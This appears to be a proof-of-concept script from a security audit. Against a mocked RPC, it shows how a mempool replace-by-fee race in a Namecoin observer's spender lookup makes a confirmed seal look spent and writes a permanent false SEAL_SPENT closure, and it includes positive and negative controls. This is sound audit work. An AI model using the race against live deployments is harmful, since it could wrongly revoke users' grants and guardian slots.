#!/usr/bin/env python3
"""PoC 07 (HIGH): ColdNamecoinObserver._find_spender_cold mempool RBF race -> false SEAL_SPENT closure.

Target: tools/nc_rpc_adapter.py:939-1006 (_find_spender_cold)
Ref:    SPEC-06 §6 / D18-B10 (false absent_from_utxo on live mempool RBF)

Demonstrates a realistic TOCTOU race in ColdNamecoinObserver._find_spender_cold():
  1. A confirmed single_use_1_of_2 grant seal UTXO `(seal_tx, 0)` is spent in mempool by M1
     (e.g. grantee submitting 0x11 execution or guardian submitting lawful halt).
  2. `gettxout(seal_tx, 0, True)` returns None (spent in mempool).
  3. `gettxspendingprevout` returns `[{"spendingtxid": M1}]` (setting `live_recheck_used = True`).
  4. Before `getrawtransaction(M1, True)` runs, M1 is fee-bumped via standard BIP-125 RBF
     into M2 (`M1` is evicted from mempool -> RPC `-5` not found; `M2` now spends `(seal_tx, 0)`).
  5. `_find_spender_cold` catches `-5`, skips `getrawmempool` fallback (`live_recheck_used=True`),
     scans confirmed blocks (none), and calls Step 4 `gettxout(seal_tx, 0, True)` -> STILL None
     because M2 spends it in mempool!
  6. `_find_spender_cold` returns `(None, True)` -> `absent_from_utxo = True` on a confirmed
     UTXO whose ONLY spend is an unconfirmed mempool RBF transaction!
  7. Feeding that ChainView to Tier1Verifier._check_seal_status() classifies the seal as
     permanently `revoked` -> `SEAL_SPENT` (burning single_use_1_of_2 grants / marking active
     guardian slots `contested_burned`)!

Exit code 0 iff exploit AND negative control reproduce cleanly.
"""

from __future__ import annotations

import copy
import sys
from typing import Any

from _audit_helpers import MAIN_GENESIS, h32, kp, make_verifier, sl, sv

import nc_rpc_adapter as nca  # type: ignore[import-not-found]


def main() -> int:
    tip_h = 750500
    now = 1770000000
    k_g, k_i, k_f = kp("c07-grantee"), kp("c07-issuer"), kp("c07-funder")
    seal_pol = {"kind": "branch", "template": "single_use_1_of_2", "keys": {"grantee": k_g["pk33"], "issuer": k_i["pk33"]}}
    seal_spk, seal_ws = sl.compile_script_policy(seal_pol)
    assert seal_ws is not None

    def bh_s(h: int) -> str:
        return h32(f"c07-blk-{h}")

    fund_tx = h32("c07-fund")
    seal_tx = h32("c07-seal-tx")
    m1_txid = h32("c07-mempool-m1")
    m2_txid = h32("c07-mempool-m2-rbf")

    sig_hex = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"
    txs_confirmed: dict[str, dict[str, Any]] = {
        fund_tx: {
            "txid": fund_tx,
            "version": 2,
            "blockhash": bh_s(tip_h - 100),
            "confirmations": 101,
            "vin": [],
            "vout": [{"n": 0, "value": 0.01, "scriptPubKey": {"hex": k_f["p2wpkh_spk"]}}],
        },
        seal_tx: {
            "txid": seal_tx,
            "version": 2,
            "blockhash": bh_s(tip_h - 10),
            "confirmations": 11,
            "vin": [{
                "txid": fund_tx,
                "vout": 0,
                "scriptSig": {"hex": ""},
                "txinwitness": [sig_hex, k_f["pk33"]],
                "sequence": 0xFFFFFFFF,
            }],
            "vout": [{"n": 0, "value": 0.0001, "scriptPubKey": {"hex": seal_spk.hex()}}],
        },
    }
    m1_tx = {
        "txid": m1_txid,
        "version": 2,
        "vin": [{
            "txid": seal_tx,
            "vout": 0,
            "scriptSig": {"hex": ""},
            "txinwitness": [sig_hex, "", seal_ws.hex()],  # branch 0 (OP_ELSE) = grantee 0x11 execution!
            "sequence": 0xFFFFFFFD,  # RBF signaling
        }],
        "vout": [{"n": 0, "value": 0.0, "scriptPubKey": {"hex": sl.encode_opreturn(0x11, h32("inv-exec")).hex()}}],
    }
    m2_tx = {
        **copy.deepcopy(m1_tx),
        "txid": m2_txid,  # RBF fee-bumped replacement!
    }
    blocks_by_hash = {bh_s(h): h for h in range(tip_h - 200, tip_h + 1)}

    def make_rpc(*, simulate_rbf_race: bool) -> Any:
        state = {"rbf_fired": False}

        def rpc(method: str, *params: Any) -> Any:
            if method == "getblockchaininfo":
                return {
                    "chain": "main",
                    "blocks": tip_h,
                    "headers": tip_h,
                    "bestblockhash": bh_s(tip_h),
                    "initialblockdownload": False,
                    "mediantime": now - 300,
                }
            if method == "getindexinfo":
                return {"txindex": {"synced": True, "best_block_height": tip_h}}
            if method == "getblockhash":
                h_req = int(params[0])
                return MAIN_GENESIS if h_req == 0 else bh_s(h_req)
            if method == "getblockheader":
                bh_req = params[0]
                h_req = blocks_by_hash[bh_req]
                t_req = now - (tip_h - h_req) * 600
                return {"hash": bh_req, "height": h_req, "confirmations": tip_h - h_req + 1, "time": t_req, "mediantime": t_req - 60}
            if method == "getrawmempool":
                # Initial snapshot taken right before M1 arrives in mempool
                return []
            if method == "gettxout":
                tid, vout = params[0], int(params[1])
                inc_mempool = bool(params[2]) if len(params) >= 3 else True
                if (tid, vout) == (seal_tx, 0):
                    # Confirmed UTXO IS unspent on-chain, spent ONLY in mempool (first by M1, then by M2!)
                    if not inc_mempool:
                        return {"value": 0.0001, "confirmations": 11, "scriptPubKey": {"hex": seal_spk.hex()}}
                    return None
                return None
            if method == "gettxspendingprevout":
                req_ops = params[0]
                if req_ops and req_ops[0]["txid"] == seal_tx and req_ops[0]["vout"] == 0:
                    if not state["rbf_fired"]:
                        if simulate_rbf_race:
                            state["rbf_fired"] = True  # M1 gets RBF-replaced by M2 right after this call!
                        return [{"txid": seal_tx, "vout": 0, "spendingtxid": m1_txid}]
                    return [{"txid": seal_tx, "vout": 0, "spendingtxid": m2_txid}]
                return []
            if method == "getrawtransaction":
                tid = params[0]
                if tid in txs_confirmed:
                    return copy.deepcopy(txs_confirmed[tid])
                if tid == m1_txid:
                    if simulate_rbf_race and state["rbf_fired"]:
                        raise RuntimeError("No such mempool or blockchain transaction (-5)")
                    return copy.deepcopy(m1_tx)
                if tid == m2_txid:
                    return copy.deepcopy(m2_tx)
                raise RuntimeError(f"No such mempool or blockchain transaction (-5): {tid}")
            if method == "getblock":
                bh_req = params[0]
                h_req = blocks_by_hash[bh_req]
                blk_txs = [copy.deepcopy(t) for t in txs_confirmed.values() if t["blockhash"] == bh_req]
                return {"hash": bh_req, "height": h_req, "tx": blk_txs}
            raise RuntimeError(f"Unhandled RPC {method}")

        return rpc

    seal_obj = {"script_policy": seal_pol, "txid": seal_tx, "vout": 0}
    v = make_verifier()

    # POSITIVE CONTROL: Mempool RBF replacement M1 -> M2 triggers false absent_from_utxo=True -> permanent SEAL_SPENT closure in FencedJournal!
    rpc_race = make_rpc(simulate_rbf_race=True)
    obs_race = nca.ColdNamecoinObserver(rpc_race, [("p1", rpc_race), ("p2", rpc_race)], network="main", clock_now_fn=lambda: now)
    cv_race = obs_race.build_chain_view(
        extra_outpoints=[(seal_tx, 0)],
        extra_policies=[seal_pol],
        credible_utc_interval=(now - 10, now + 10),
    )
    out_race = cv_race["txs"][seal_tx]["outputs"]["0"]
    j_race = sv.FencedJournal(h32("c07-j"), chain_scope=("main", MAIN_GENESIS))
    gid = h32("c07-grant-id")
    st_race, code_race, sp_race = v.evaluate_single_use_seal(
        seal_obj, m2_txid, h32("inv-exec"), 1, sv.ChainView(cv_race), journal=j_race, grant_id=gid
    )
    closure_written = j_race.lookup_closure({"subject_id": gid, "subject_kind": "grant"})
    print(f"[POS] Mempool RBF M1->M2 race: output={out_race}, evaluate_single_use_seal=({st_race!r}, {code_race!r}), permanent_journal_closure={closure_written}")
    assert out_race.get("absent_from_utxo") is True and "spent_by_txid" not in out_race, out_race
    assert st_race == "revoked" and code_race == "SEAL_SPENT", (st_race, code_race, sp_race)
    assert closure_written is not None and closure_written.get("cause") == "SEAL_SPENT", closure_written

    # NEGATIVE CONTROL: Without RBF eviction between the two RPCs, M1 is observed as unconfirmed mempool spend (NOT absent_from_utxo, NO permanent closure!)
    rpc_ok = make_rpc(simulate_rbf_race=False)
    obs_ok = nca.ColdNamecoinObserver(rpc_ok, [("p1", rpc_ok), ("p2", rpc_ok)], network="main", clock_now_fn=lambda: now)
    cv_ok = obs_ok.build_chain_view(
        extra_outpoints=[(seal_tx, 0)],
        extra_policies=[seal_pol],
        credible_utc_interval=(now - 10, now + 10),
    )
    out_ok = cv_ok["txs"][seal_tx]["outputs"]["0"]
    j_ok = sv.FencedJournal(h32("c07-j-ok"), chain_scope=("main", MAIN_GENESIS))
    st_ok, code_ok, _ = v.evaluate_single_use_seal(
        seal_obj, m1_txid, h32("inv-exec"), 1, sv.ChainView(cv_ok), journal=j_ok, grant_id=gid
    )
    closure_ok = j_ok.lookup_closure({"subject_id": gid, "subject_kind": "grant"})
    print(f"[NEG] No RBF race (M1 retrieved cleanly): absent_from_utxo={out_ok.get('absent_from_utxo')}, spent_by_txid={out_ok.get('spent_by_txid')}, status=({st_ok!r}, {code_ok!r}), permanent_closure={closure_ok}")
    assert not out_ok.get("absent_from_utxo"), out_ok
    assert out_ok.get("spent_by_txid") == m1_txid and cv_ok["txs"][m1_txid]["in_mempool"] is True
    assert closure_ok is None, closure_ok

    print("SUCCESS: PoC 07 reproduced ColdNamecoinObserver mempool RBF race -> false SEAL_SPENT on draft.18.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
